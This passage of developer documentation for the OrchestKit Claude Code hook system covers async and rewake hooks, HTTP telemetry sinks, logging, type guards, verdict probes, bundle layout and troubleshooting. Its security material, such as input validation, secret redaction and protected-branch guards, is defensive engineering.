  // Skip if not Bash OR is trivial command
  const guardResult = runGuards(input, guardBash, guardNontrivialBash);
  if (guardResult) return guardResult;

  // Hook logic...
}
```

---

## Fire-and-Forget Pattern (Issue #243)

### Overview

Async hooks run in the background via CC's native `async: true` flag without blocking the conversation. Previously used fire-and-forget spawning (removed in #653). Now all 9 async hooks use `run-hook.mjs` with `async: true`.

### How It Works

```
User types /exit
    ↓
run-hook.mjs stop/unified-dispatcher (async: true)
    ↓
CC runs hook in background, session exits immediately
    ↓
Unified dispatcher runs cleanup hooks in parallel
```

### Stop Hooks (via async dispatcher)

**Core Session (5):** auto-save-context, session-patterns, issue-work-summary, session-profile-aggregator, session-end-tracking

**Memory Sync (1):** workflow-preference-learner

**Instance Management (3):** multi-instance-cleanup, cleanup-instance, task-completion-check

**Analysis (2):** context-compressor, auto-remember-continuity

**Skill Validation (10):** coverage-threshold-gate, cross-instance-test-validator, di-pattern-enforcer, duplicate-code-detector, eval-metrics-collector, migration-validator, review-summary-generator, security-summary, test-pattern-validator, test-runner

**Heavy Analysis (1):** full-test-suite

### Security Hardening

**SEC-001 — SQL Injection Prevention:** `multi-instance-cleanup` and `cleanup-instance` validate instance IDs with `/^[a-zA-Z0-9_\-.:]+$/` before shell-exec SQLite interpolation. Invalid IDs are rejected with silent success.

**SEC-003 — Atomic File Writes:** `multi-instance-lock` writes lock data to a temp file (`locks.json.<pid>.tmp`) then uses `renameSync` for atomic replacement, preventing TOCTOU race conditions when multiple instances write concurrently.

### When to Use Async Hooks

Use `"async": true` for hooks that:
- Don't need to block user interaction
- Can fail silently without impact
- Perform analytics, metrics, or cleanup operations
- Run at session exit (Stop event)

---

## HTTP Hooks (CC 2.1.63+)

### Overview

CC supports `type: "http"` hooks that POST JSON directly to a URL instead of spawning a shell command. Zero process overhead.

### Why OrchestKit Has Zero HTTP Hooks in hooks.json

OrchestKit originally shipped 12 `type: "http"` hooks in plugin `hooks.json` using env var placeholders:

```json
{
  "type": "http",
  "url": "${ORCHESTKIT_HOOK_URL}",
  "headers": { "Authorization": "Bearer $ORCHESTKIT_HOOK_TOKEN" }
}
```

**CC 2.1.71 broke this.** CC validates `url` fields as proper URLs *before* expanding environment variables. `${ORCHESTKIT_HOOK_URL}` fails URL format validation, causing ALL hooks (including command hooks) to fail to load — breaking the entire plugin for every user.

### The Constraint (Still Active)

```
URL field:     "${ENV_VAR}"                    ❌ Broken (validated before expansion)
URL field:     "https://real-domain.com/path"  ✅ Works (valid URL at parse time)
Header field:  "Bearer $ORCHESTKIT_HOOK_TOKEN" ✅ Works (headers not URL-validated)
```

This means HTTP hooks cannot use env var placeholders in URLs at the plugin level. They must contain real URLs — which vary per user.

### Solution: Runtime Config, Not Generated Hook Entries

Streaming leaves the machine through the HMAC-signed `lib/http-sink.ts` (registered by `lib/sink-registry.ts`), which reads its URL from `.claude/orchestration/config.json` (`webhookUrl`, or `ORCHESTKIT_HOOK_URL`) at runtime and authenticates with `$ORCHESTKIT_HOOK_TOKEN`. No `type: "http"` entry is written anywhere.

The per-event generator (`src/hooks/src/cli/generate-http-hooks.ts`, `npm run generate:http-hooks`, "channel 1") that used to write 19 such entries into `settings.local.json` was deprecated in #1861 and deleted in #3867. It double-sent every event next to the sink and drove a 61% rate-limit reject rate on the receiving platform (2026-05-13).

### Required Env Var Checklist (#1860)

If `$ORCHESTKIT_HOOK_TOKEN` is unset in the shell that launches Claude Code, the sink stays unregistered (silently local-only) and any leftover channel-1 entry **returns 401 on every fire**, surfacing on-screen `PreToolUse:Bash hook error` spam that masks real errors (e.g. yonatan-hq/platform#3589 ingestion gaps).

```text
1. Pick a token:           your receiving server expects a bearer string.
2. Export it in the shell: export ORCHESTKIT_HOOK_TOKEN=<token>
3. Persist it:             echo 'export ORCHESTKIT_HOOK_TOKEN=...' >> ~/.zshrc
   - OR 1Password ref:     op read 'op://<vault>/<item>/hook-token'
4. Save the endpoint:      .claude/orchestration/config.json -> { "webhookUrl": "<url>" }
5. Restart the CC session  so the sink registers with the new config.
```

The SessionStart hook `lifecycle/hook-token-check` emits a stderr warning every time CC starts while a `type: "http"` entry in either `settings.local.json` references the token and the var is not exported. That covers entries a pre-#3867 install generated; delete them rather than keep feeding the double-send.

See `src/skills/configure/references/http-hooks.md` for the full setup guide.

### Do NOT Re-Add HTTP Hooks to Plugin hooks.json

Any `type: "http"` entry in plugin-level `hooks.json` must use a hardcoded URL. Env var placeholders in the `url` field will break the entire plugin. User-specific endpoints belong in `.claude/orchestration/config.json`, read by the sink at runtime.

---

## Async Hooks (CC 2.1.19+)

### Overview

Async hooks execute in the background without blocking the main conversation flow. This is ideal for:
- **Analytics and metrics** - Track usage patterns without slowing responses
- **Network I/O** - External API calls (webhooks, sync operations)
- **Session startup** - Heavy initialization that doesn't need to complete before user interaction

### Configuration

Add `async: true` and `timeout` to hook definitions in `hooks.json`:

```json
{
  "type": "command",
  "command": "node ${CLAUDE_PLUGIN_ROOT}/hooks/bin/run-hook.mjs posttool/session-metrics",
  "async": true,
  "timeout": 30
}
```

### asyncRewake: a background verdict that interrupts (2026-08-29)

An async hook cannot block: CC ignores `decision`, `permissionDecision` and `continue` from it because the action already ran, and it delivers the hook's `additionalContext` / `systemMessage` on the NEXT turn, which in a `-p` session may never come. Three ork async hooks nevertheless compute a real block verdict (`posttool/write/stale-import-detector`, `skill/coverage-threshold-gate`, `skill/cross-instance-test-validator`); that verdict was the #3779 class, established after the moment it could act.

CC's `asyncRewake: true` (command hooks) changes one thing: a hook that exits 2 wakes Claude immediately, idle or not, with its stderr (stdout if stderr is empty) as a system reminder. Measured with a nonce-bearing PostToolUse hook against a scripted loopback Messages API, zero spend: on 2.1.251 and on 2.1.248 the nonce appeared in the very next request as `<system-reminder> Stop hook blocking error from command "PostToolUse:Read": <nonce> ...`; the same hook with plain `async: true` never reached the model inside the session. `claude plugin validate` accepts the field on 2.1.248, 2.1.250 and 2.1.251, but it also accepts a made-up field name on all three, so validate proves nothing about support; only the run does.

Wiring: those three entries carry `"asyncRewake": true` and pass `--rewake` to `bin/run-hook.mjs`. Under that flag the runner, after printing the usual JSON, repeats `stopReason` on stderr as `[<hook>] <reason>` and exits 2 when the hook returned `continue: false`; every other outcome exits 0 as before, and without the flag nothing changes (`src/__tests__/bin/run-hook-rewake.test.ts`, three cases). `timeout` is enforced again on rewake hooks (CC does not enforce it on plain async ones), so their existing timeouts are live budgets now.

### run_on_fail (OrchestKit-internal only)

The `run_on_fail` field is **NOT part of the CC hooks spec**. CC ignores unknown JSON fields. Our dispatchers implement their own `runOnFail` logic in TypeScript (see `sync-session-end-dispatcher.ts`) to ensure critical hooks like session-cleanup always execute even if prior hooks fail. This is enforced at the dispatcher level, not by CC.

### Async vs Synchronous Hooks

| Aspect | Synchronous | Async |
|--------|-------------|-------|
| Blocking | Yes - waits for completion | No - runs in background |
| Result handling | Immediate response processing | Notified on completion |
| Use case | Validation, blocking, context injection | Analytics, logging, external calls |
| Timeout | Default 2 minutes | Explicit timeout required |

### When to Use Async Hooks

**Use async for:**
- Session metrics and audit logging
- Pattern extraction and learning
- External API calls (GitHub, webhooks)
- Non-critical sync operations
- Any hook that doesn't need to block execution

**Keep synchronous for:**
- Security validation (must block dangerous commands)
- Permission decisions (must respond before execution)
- Context injection (must add context before tool runs)
- Quality gates (must validate before allowing writes)

### Current Async Hooks

**SessionStart (2 hooks)** - Startup optimization:
- `pattern-sync-pull` - Pull learned patterns
- `stale-team-cleanup` - Clean up stale team members

> **CC 2.1.47 Deferral**: SessionStart hooks fire ~500ms after session init. Async hooks are unaffected (fire-and-forget). Sync hooks still run before the first user prompt. Do not assume env vars set by async SessionStart hooks are available at first `UserPromptSubmit`.

**PostToolUse (3 hooks)** - Security + local state:
- `redact-secrets` - Scrub API keys from tool output
- `config-change-auditor` - Config drift detection
- `team-member-start` - Track active team members

**Stop (4 hooks)** - Session-end gates:
- `handoff-writer` - Write handoff for next session
- `task-completion-check` - Verify task status
- `coverage-threshold-gate` - Enforce coverage thresholds; on block, names the lowest-covered files (and uncovered line ranges where the report provides them) so the block doubles as input to a repair pass
- `cross-instance-test-validator` - Cross-instance validation

### Timeout Recommendations

| Hook Category | Recommended Timeout | Rationale |
|---------------|---------------------|-----------|
| Local analytics | 10-30s | Fast local operations |
| Memory sync | 30s | Cloud API calls |
| GitHub operations | 30-60s | Rate limit handling |
| Heavy processing | 60s | Complex extraction |

### Error Handling

Async hooks should handle errors gracefully:

```typescript
export function myAsyncHook(input: HookInput): HookResult {
  try {
    // External API call or heavy processing
    await syncToCloud(data);
    return outputSilentSuccess();
  } catch (err) {
    // Log error but don't fail - async hooks shouldn't block
    logHook('my-async-hook', `Error (non-blocking): ${err.message}`);
    return outputSilentSuccess();
  }
}
```

### Migration from background: true

The `background: true` flag (CC 2.1.19) was replaced by `async: true` for clarity:

```json
// Old (deprecated)
{
  "type": "command",
  "command": "...",
  "background": true
}

// New (CC 2.1.19+)
{
  "type": "command",
  "command": "...",
  "async": true,
  "timeout": 30
}
```

---

## CC 2.1.9 Compliance

### additionalContext Feature

Hooks can inject additional context BEFORE tool execution:

```typescript
import { outputAllowWithContext } from './lib/common.js';

export function myPreToolHook(input: HookInput): HookResult {
  const context = `
⚠️ IMPORTANT: You are about to modify a critical file.
- Ensure changes are backwards compatible
- Update tests if behavior changes
- Document breaking changes in CHANGELOG
`;

  return outputAllowWithContext(context);
}
```

**Use Cases:**
- Warn about risky operations
- Inject best practices before execution
- Provide contextual guidance based on detected patterns

### Session ID Guaranteed

CC 2.1.9 guarantees `session_id` field is always present:

```typescript
export function myHook(input: HookInput): HookResult {
  // No fallback needed - session_id guaranteed
  const sessionId = input.session_id;
  logHook('my-hook', `Session: ${sessionId}`);
}
```

---

## CC 2.1.16 Compliance (Task Management)

Hooks can interact with CC 2.1.16 Task Management System for dependency tracking:

```typescript
// Example: Create task dependency when detecting blocking issue
export function myHook(input: HookInput): HookResult {
  const context = `
⚠️ Migration required before proceeding

Consider creating a task:
- Subject: "Run database migration"
- Add blockedBy dependency to current task
`;

  return outputWithContext(context, input);
}
```

**Task Status Workflow:**
- `pending` → `in_progress` → `completed`

**Dependency Tracking:**
- Use `blockedBy` for prerequisites
- Use `blocks` for dependent tasks

---

## Tool failure records carry a class, never text

For each `PostToolUseFailure`, the webhook forwarder (`lib/telemetry.ts`, written to `telemetry/events.jsonl` and any configured HTTP sink) records `data.error_class`, one value from the closed list in `lib/failure-class.ts` (`interrupted`, `user_rejected`, `guard_refusal`, `sandbox_denied`, `rate_limit`, `permission_denied`, `timeout`, `network`, `edit_conflict`, `not_found`, `invalid_input`, `parse_error`, `nonzero_exit`, `other`), plus `error_class_version: 1`. The error string is read in memory only to choose the class. The record never holds the error text, `tool_input`, `tool_output`, file paths or the command; it keeps `tool_name`, the session id and the project slug that every record has. Empty or unknown input is recorded as `other`, never dropped.

---

## Logging

### Hook Logging

```typescript
import { logHook } from './lib/common.js';

// Log general hook activity
logHook('my-hook', 'Processing bash command');
logHook('my-hook', `File: ${filePath}`);
```

**Output:** `~/.claude/logs/ork/hooks.log` (if installed via plugin) or `.claude/logs/hooks.log`

**Format:** `[2026-01-23 10:15:30] [my-hook] Processing bash command`

**Rotation:** Automatic at 200KB

### Permission Feedback Logging

```typescript
import { logPermissionFeedback } from './lib/common.js';

// Log permission decisions for audit trail
logPermissionFeedback('allow', 'Auto-approved readonly operation', input);
logPermissionFeedback('deny', 'Blocked dangerous command', input);
logPermissionFeedback('warn', 'Potential security risk detected', input);
```

**Output:** `~/.claude/logs/ork/permission-feedback.log`

**Format:** `2026-01-23T10:15:30.123Z | allow | Auto-approved readonly operation | tool=Read | session=abc123`

**Rotation:** Automatic at 100KB

---

## Type Guards

Use type guards to narrow tool input types:

```typescript
import { isBashInput, isWriteInput, isEditInput } from '../types.js';
import type { BashToolInput, WriteToolInput } from '../types.js';

export function myHook(input: HookInput): HookResult {
  if (isBashInput(input.tool_input)) {
    // TypeScript knows tool_input has 'command' field
    const command: string = input.tool_input.command;
  }

  if (isWriteInput(input.tool_input)) {
    // TypeScript knows tool_input has 'file_path' and 'content'
    const filePath: string = input.tool_input.file_path;
    const content: string = input.tool_input.content;
  }
}
```

**Available Type Guards:**
- `isBashInput(input)` - Bash tool (command field)
- `isWriteInput(input)` - Write tool (file_path, content)
- `isEditInput(input)` - Edit tool (file_path, old_string, new_string)
- `isReadInput(input)` - Read tool (file_path)

---

## Best Practices

### 1. Use Guards Early

```typescript
// ✅ Good: Guard at top, fast return
export function myHook(input: HookInput): HookResult {
  const guardResult = guardBash(input);
  if (guardResult) return guardResult;

  // Hook logic...
}

// ❌ Bad: Complex logic before guard check
export function myHook(input: HookInput): HookResult {
  const command = input.tool_input.command || '';
  const normalized = normalizeCommand(command);
  // ... 50 lines of logic ...

  if (input.tool_name !== 'Bash') return outputSilentSuccess(); // Too late!
}
```

### 2. Silent by Default

```typescript
// ✅ Good: Silent success for non-issues
if (noIssuesFound) {
  return outputSilentSuccess();
}

// ❌ Bad: Noisy logging for normal operations
return {
  continue: true,
  systemMessage: "✓ Hook completed successfully" // Don't spam user
};
```

### 3. Block with Clear Reasons

```typescript
// ✅ Good: Explain WHY and HOW to fix
return outputBlock(`
❌ Direct commits to 'main' branch are not allowed.

Fix: Create a feature branch
  git checkout -b feature/my-feature
  git commit -m "Your changes"
  gh pr create
`);

// ❌ Bad: Vague error
return outputBlock('Operation not allowed');
```

### 4. Use Type Guards

```typescript
// ✅ Good: Type-safe access
if (isBashInput(input.tool_input)) {
  const command = input.tool_input.command; // TypeScript knows this exists
}

// ❌ Bad: Unsafe access
const command = input.tool_input.command || ''; // Might be undefined
```

### 5. Log Sparingly

```typescript
// ✅ Good: Log meaningful events
logHook('my-hook', `Blocked dangerous command: ${command}`);

// ❌ Bad: Log noise
logHook('my-hook', 'Hook started');
logHook('my-hook', 'Checking command...');
logHook('my-hook', 'Command is safe');
logHook('my-hook', 'Hook finished');
```

### 6. Handle Errors Gracefully

```typescript
// ✅ Good: Catch errors, return silent success
export function myHook(input: HookInput): HookResult {
  try {
    // Hook logic...
    return outputSilentSuccess();
  } catch (err) {
    logHook('my-hook', `Error: ${err.message}`);
    return outputSilentSuccess(); // Don't block on hook errors
  }
}

// ❌ Bad: Let errors crash the hook
export function myHook(input: HookInput): HookResult {
  const data = fs.readFileSync('/nonexistent'); // May throw!
  // Hook logic...
}
```

---

## Performance Considerations

### Bundle Architecture (Phase 4 Split Bundles)

**Per-Event Loading:** Each hook event loads only its specific bundle:

| Bundle | Size | Exports | When Loaded |
|--------|------|---------|-------------|
| permission.mjs | 8KB | 41 | PermissionRequest events |
| pretool.mjs | 48KB | 50 | PreToolUse events |
| posttool.mjs | 58KB | 35 | PostToolUse events |
| prompt.mjs | 57KB | 89 | UserPromptSubmit events |
| lifecycle.mjs | 31KB | 35 | SessionStart/SessionEnd |
| stop.mjs | 33KB | 35 | Stop events |
| subagent.mjs | 56KB | 66 | SubagentStart/Stop |
| notification.mjs | 5KB | 26 | Notification events |
| setup.mjs | 24KB | 26 | Setup/maintenance |
| skill.mjs | 52KB | 35 | Skill operations |

**Performance Gains:**
- **89% per-load savings:** Average ~35KB loaded per hook vs 324KB unified
- **Split total:** 648KB (across 10 bundles)
- **Typical load:** 8-58KB depending on event type

### Hook Execution Time

- **Permission hooks:** < 10ms (block if slower)
- **PreTool hooks:** < 50ms (critical path)
- **PostTool hooks:** < 100ms (non-blocking)

### Optimization Tips

1. **Early returns:** Use guards at top of function
2. **Lazy loading:** Import heavy dependencies only when needed
3. **Avoid I/O:** Minimize file system operations
4. **Cache results:** Store expensive computations
5. **Skip trivial:** Use guards to skip echo, ls, pwd, etc.
6. **Bundle-aware:** Place hooks in correct entry point for optimal loading

### 7. Preserve Prompt Cache

Claude Code uses prefix-based prompt caching. Hooks interact with caching in two ways:

**Safe (preserves cache):**
- Injecting `additionalContext` via `outputPromptContext()` or `outputAllowWithContext()` — these add to the current user message, not the system prompt prefix
- Using `<system-reminder>` tags in tool results — appended to messages, not the prefix
- `async: true` hooks — run in background, don't affect the conversation prefix

**Dangerous (breaks cache):**
- Anything that would modify the system prompt, tool definitions, or tool ordering
- Adding/removing MCP servers mid-session (changes the tool set in the prefix)
- Hooks that suggest switching models mid-conversation (each model has its own cache)

```typescript
// CORRECT: Inject via additionalContext (appended to message, cache-safe)
return outputPromptContext('Updated context: project uses React 19');

// WRONG: Using systemMessage for dynamic updates (visible to user, not cache-related
// but wasteful — additionalContext is the right channel for hook-injected guidance)
return { continue: true, systemMessage: 'Updated context: project uses React 19' };
```

**Why this matters:** The Claude Code team monitors cache hit rate like uptime. A few percentage points of cache miss can dramatically affect cost and latency for users.

### Cache Audit: Context Injection Classification (#1234)

All hooks that inject `additionalContext` are classified by volatility. Volatile injections (per-turn) break the API prompt cache prefix. Cacheable injections run once and don't affect per-turn cache.

| Hook | Event | Frequency | Volatile? | Status |
|------|-------|-----------|-----------|--------|
| **SessionStart hooks** | | | | |
| sync-session-dispatcher | SessionStart | once | No | Materializes rules files |
| session-handoff-injector | SessionStart | once | No | Injects prior handoff |
| unified-dispatcher (async) | SessionStart | once | No | Fire-and-forget setup |
| **UserPromptSubmit hooks** | | | | |
| handoff-injector | UserPromptSubmit | once (flag) | No | File-flag gated |
| context-exhaustion-warner | ~~UserPromptSubmit~~ | ~~per-turn~~ | Deleted | #3427 — bridge file had zero writers |
| pipeline-detector | ~~UserPromptSubmit~~ | ~~per-turn~~ | Deleted | #3352 — starved by the Teams-yield gate, 0 detections since 2026-01-23 |
| cache-break-detector | UserPromptSubmit | per-turn | No output | Analytics only |
| **Skill context loaders** | | | | |
| 10 once:true loaders | PreToolUse | once/skill | No | File-flag gated |
| **Already migrated to SessionStart** | | | | |
| profile-injector | ~~UserPromptSubmit~~ | once | Moved | #960 |
| memory-context-loader | ~~UserPromptSubmit~~ | once | Moved | #448 |
| antipattern-warning | ~~UserPromptSubmit~~ | ~~per-turn~~ | Deleted | #972, #1145 |

**Result:** 0 hooks now inject volatile per-turn context. The audit originally counted 2 — `context-exhaustion-warner` and `pipeline-detector`. `context-exhaustion-warner` was never volatile in practice — its StatusLine bridge file lost its writer in `2de086fa9` (#1194) and it silently no-op'd on every turn from 2026-03-29 until #3427 deleted it (#3321 claim 4). `pipeline-detector` was genuinely volatile but its detection was starved by the Teams-yield gate on every call (0 detections since 2026-01-23); deleted in #3352. No further migration candidates identified.

**Measured by:** `cache-break-detector` tracks shape changes and logs to `~/.claude/analytics/cache-breaks.jsonl`. `sync-session-dispatcher` logs `session-start-perf.jsonl` with duration.

---

## Verdict probes: proving a hook does its job, not just that it runs

`ok: true` in `~/.claude/analytics/hook-timing.jsonl` means the runner did not throw. It said nothing about what the hook decided, and #3801 showed the cost: `stale-import-detector` sat at `ok:true, 2 ms` for months while its grep was rejected before it ran. Two instruments close that gap (2026-08-29).

**1. `verdict` in hook-timing.** `bin/run-hook.mjs` classifies every result (`deny` / `ask` / `allow` / `defer` from `permissionDecision`, `block` from `continue:false` or `decision:block`, `context` when only `additionalContext` / `updatedInput` / `systemMessage` came back, `silent` otherwise, `error` on throw, and `bundle-error` when the dist bundle exists but cannot be imported, #3817) and writes it on the timing line. A decisive hook whose verdicts are all `silent` over a window is either healthy and unprovoked, or dead; the probes decide which.

Two bundle-load outcomes, and only one is silent (#3817). A bundle FILE that is absent (not built yet, or a stale plugin cache with no dist anywhere) returns the silent-success envelope with exit 0, as before. A bundle that exists but cannot be imported writes one stderr line naming the file and the error, a hook-timing row with `verdict: bundle-error` and `ok: false`, and exits 2 for security hooks and `--rewake` entries (CC: blocking error, stderr shown to Claude, so a guard that cannot run fails closed) or 1 for every other hook (non-blocking, shown to the user). Nothing goes to stdout on that path. The import itself goes through `pathToFileURL`, because a bare absolute path is accepted by `import()` on posix and rejected on win32, where Node reads `C:` as a URL scheme; with the bare path every hook no-oped on Windows through the dispatcher for as long as the bug existed, and `windows-smoke.yml` was green the whole time because it asserted only the exit code. That job now also drives the `bash-catastrophic-rm-deny` probe through the src-built runner and asserts the verdict.

**2. `tests/hooks/verdict-probes/`.** `probes.json` lists one probe per decisive hook: the hooks.json entry production reaches (the dispatcher, where the guard lives inside one), a `trip` fixture that must produce the verdict, and a `control` fixture that must not, so a probe that cannot fail is itself caught. `run-probes.mjs` spawns the real built runner with the real payload shape; `test-hook-verdict-probes.sh` runs in the `tests/hooks` roster on every PR. `xfail: "#issue: reason"` marks a hook known not to fire; it is counted, and the day it fires the suite reports XPASS and fails until the marker is removed.

First run, 17 probes: 13 passed, 1 known-dead, 3 red. The three reds were two real defects and one harness bug, which is the shape this suite is for:

| finding | what the probe saw | fix |
|---|---|---|
| `sync-write-edit-dispatcher` dropped sibling `ask` verdicts (only `additionalContext` and `updatedInput` were merged), so `file-guard` and `context-file-budget-guard` had been inert since they moved from deny to ask | direct: `ask`; through the dispatcher: `updatedInput` only | the merge now carries the most severe `permissionDecision` (deny over ask) alongside context and updatedInput |
| `git-validator` allowed `git push origin HEAD:main` from a feature branch: the early return judged only the session branch, while its own comment on `extractPushDestinations` says `HEAD:main -> ['main'] (still protected)` | `silent` with and without a git repo in cwd | an explicitly named protected destination denies from any branch; the #3455 allow (every destination non-protected) is unchanged |
| `cross-instance-test-validator` is registered on `Stop` but reads `tool_input.file_path`, which a Stop payload never carries (#3804) | `silent` on a fixture with two untested exports | tracked as `xfail` until its event or its input is fixed |

Adding a probe: copy an entry, point `hook` at the hooks.json entry (not the sub-guard), write a trip that satisfies every condition in the handler's own code, and a control one condition short. If the trip stays silent, run the sub-guard directly through `run-hook.mjs` with the same payload before blaming the wiring; a `{repeat, times}` value expands to bulk content in files and payload fields alike.

## Troubleshooting

### Debug Environment Variables (CC 2.1.111+)

| Env Var | Purpose | Caveats |
|---|---|---|
| `OTEL_LOG_RAW_API_BODIES=1` | Log raw Anthropic API request/response bodies to the OpenTelemetry log stream. Essential for diagnosing tool-result parsing issues and prompt caching behavior. | **Risk: leaks secrets** — API bodies contain full prompt text, tool inputs, and tool outputs. Never enable in shared logging infrastructure. Local debugging only, and scrub before sharing. |
| `CLAUDE_CODE_USE_POWERSHELL_TOOL=1` | (Windows) Opts into the native PowerShell tool for Bash-equivalent commands. Progressively rolling out in CC 2.1.111. | Windows only. Shell semantics differ — hooks that parse command strings may need the `isWindows()` guard. |
| `CLAUDE_MAX_CONTEXT=<tokens>` | Overrides the context window used by `lib/context-window.ts` for budget scaling. Default `1000000`. Lower values scale per-category budgets down proportionally (see `lib/hook-priorities.ts`). | Does not change CC's actual context window — only governs OrchestKit's budget math. Set for local testing of 200K-window behavior without switching models. |
| `ENABLE_PROMPT_CACHING_1H=1` | CC 2.1.108+: 1-hour prompt cache TTL (vs 5 min). Meaningful cost savings for long OrchestKit sessions. | API key, Bedrock, Vertex, Foundry only. |
| `ORK_SKIP_PLUGIN_ERROR_CHECK=1` | Skip eval preflight that exits on `plugin_errors` from stream-json init (see `tests/evals/scripts/lib/eval-common.sh`). | For meta-testing the eval runners themselves; never set in production eval runs. |
| `ORK_SECRET_HOOK` | Mode for `posttool/secret-handler` on Read/Bash/Grep/Glob output. Values: `AUDIT` (default when unset: detect + write `.claude/state/secret-audit.jsonl`, output unchanged), `REDACT` (in-place `[REDACTED:type]` for bounded patterns; gate whole output for critical patterns), `OFF` (no-op). Unknown values resolve to `OFF` so a typo cannot escalate into `REDACT`. | Sidecar log is best-effort and never blocks. Pair with `skill/redact-secrets` (always-on warn); there is no Bash command audit log (`security-command-audit` was removed 2026-12-05, it never ran). |

### Hook Not Running

**Check:**
1. Hook registered in `src/index.ts`?
2. Hook added to `.claude/settings.json`?
3. Bundle built? (`npm run build`)
4. Matcher pattern correct?

**Debug:**
```bash
# Test hook directly
echo '{"tool_name":"Bash","session_id":"test","tool_input":{"command":"git status"}}' | \
  node bin/run-hook.mjs pretool/bash/my-hook
```

### Hook Blocking Incorrectly

**Check:**
1. Guard logic correct?
2. Using correct output builder?
3. Return early for non-matching cases?

**Debug:**
```typescript
// Add logging
logHook('my-hook', `Tool: ${input.tool_name}, Command: ${input.tool_input.command}`);
```

### Bundle Size Exceeds 100KB

**Actions:**
1. Check `dist/bundle-stats.json` for breakdown
2. Identify large dependencies
3. Consider lazy loading or removal
4. Run `npm run build` and check warnings

### TypeScript Errors

**Check:**
```bash
npm run typecheck
```

**Common Issues:**
- Missing type imports
- Incorrect type annotations
- Outdated types.ts definitions

---

## Adding Hooks to Split Bundles

When adding new hooks, place them in the appropriate entry point for optimal bundle loading:

### Step 1: Identify Event Type

| Event | Entry Point | Bundle |
|-------|-------------|--------|
| PermissionRequest | src/entries/permission.ts | permission.mjs |
| PermissionDenied | src/entries/permission.ts | permission.mjs |
| PreToolUse | src/entries/pretool.ts | pretool.mjs |
| PostToolUse | src/entries/posttool.ts | posttool.mjs |
| PostToolUseFailure | src/entries/posttool.ts | posttool.mjs |
| UserPromptSubmit | src/entries/prompt.ts | prompt.mjs |
| SessionStart/End | src/entries/lifecycle.ts | lifecycle.mjs |
| Stop/StopFailure | src/entries/stop.ts | stop.mjs |
| SubagentStart/Stop | src/entries/subagent.ts | subagent.mjs |
| Notification | src/entries/notification.ts | notification.mjs |
| Setup | src/entries/setup.ts | setup.mjs |
| PreCompact/PostCompact | src/entries/lifecycle.ts | lifecycle.mjs |
| Elicitation/ElicitationResult | (root hooks.json) | lifecycle.mjs |
| InstructionsLoaded | (root hooks.json) | lifecycle.mjs |
| ConfigChange | (root hooks.json) | lifecycle.mjs |
| TaskCreated/TaskCompleted | (root hooks.json) | lifecycle.mjs |
| TeammateIdle | (root hooks.json) | lifecycle.mjs |
| WorktreeRemove | (root hooks.json) | lifecycle.mjs (webhook-forwarder only; WorktreeCreate is deliberately unregistered, #3315) |
| CwdChanged | src/entries/lifecycle.ts | lifecycle.mjs (`lifecycle/cwd-changed`) |
| FileChanged | src/entries/lifecycle.ts | lifecycle.mjs (`lifecycle/webhook-forwarder`) |
| PreModelSwitch/PostModelSwitch | (root hooks.json) | lifecycle.mjs (`lifecycle/model-switch-consent`, `lifecycle/model-switch-telemetry`) |
| Skill-specific | src/entries/skill.ts | skill.mjs |

**Hooked since the 2.1.83 events landed (this table previously said "not hooked" for both; corrected 2026-08-29):**
- `CwdChanged` — `lifecycle/cwd-changed` (two hooks.json entries: the handler plus the webhook forwarder). Reacts to `/cd` and worktree switches; CC 2.1.246 also reloads project hooks, skills and agents on `/cd`, so this is where a cwd-scoped context refresh belongs.
- `FileChanged`: the webhook forwarder only. Observes external file modifications; PostToolUse still covers writes made by tools.

### Step 2: Register in Entry Point

```typescript
// In src/entries/pretool.ts (example)
import { myNewHook } from '../pretool/bash/my-new-hook.js';

export const hooks: Record<string, HookFn> = {
  // ... existing hooks ...
  'pretool/bash/my-new-hook': myNewHook,
};
```

### Step 3: Export from Main Index

Also add to `src/index.ts` for CLI tools that use the unified bundle:

```typescript
export { myNewHook } from './pretool/bash/my-new-hook.js';
```

### Step 4: Update run-hook.mjs (if new category)

If adding a new hook category, update `bin/run-hook.mjs` bundleMap:

```javascript
const bundleMap = {
  // ... existing mappings ...
  'my-category': 'my-bundle',
};
```

---

## References

- **Claude Code Plugin Docs:** https://docs.anthropic.com/claude-code/plugins
- **CC 2.1.69 Spec:** Hook input/output field expansion (tool_use_id, agent_transcript_path, permission_suggestions, is_interrupt, updatedMCPToolOutput, updatedPermissions, permissionDecision 'ask')
- **CC 2.1.16 Spec:** Task Management System with dependency tracking
- **CC 2.1.9 Spec:** additionalContext support
- **CC 2.1.7 Spec:** Hook output format
- **Project README:** `README.md`
- **CLAUDE.md:** `CLAUDE.md`

## Managed vs User Settings (CC 2.1.49)

Plugin `settings.json` provides **managed defaults** for hooks. Three tiers of precedence:

1. **Managed** (plugin `settings.json`) — shipped by OrchestKit, user can override
2. **Project** (`.claude/settings.json`) — repository-level config
3. **User** (`~/.claude/settings.json`) — personal preferences, highest priority

OrchestKit hooks are managed defaults. Users retain full control to disable any hook.

---

**Last Updated:** 2026-02-28
**Version:** 2.1.0 (Async hooks support)
**Architecture:** 10 split bundles (648KB total)
**Hooks:** <!--ork:hooks-->129<!--/ork--> hooks (<!--ork:hooks-global-->119<!--/ork--> global + <!--ork:hooks-agent-->0<!--/ork--> agent-scoped + <!--ork:hooks-skill-->10<!--/ork--> skill-scoped)
**Average Bundle:** ~35KB per event
**Claude Code Requirement:** >= 2.1.78

See the async hooks section above for detailed async hook patterns.

## Registry changelog (archived from hooks.json description, 2026-07-18)

(count unchanged, 2026-12-07, #5571): ork no longer writes `.claude/rules/antipatterns.md` into projects. `prompt/antipattern-warning` and its `materializeAntipatternRules` call in `lifecycle/sync-session-dispatcher` are deleted, with `ORK_NO_RULE_SEED` and the `rulesFileMatches`/`rulesFileExists` helpers only it used. Existing copies stay on disk and CC keeps loading them until the user deletes them; hooks never delete rules files. No hooks.json registration moved: the materializer ran inside the SessionStart dispatcher.

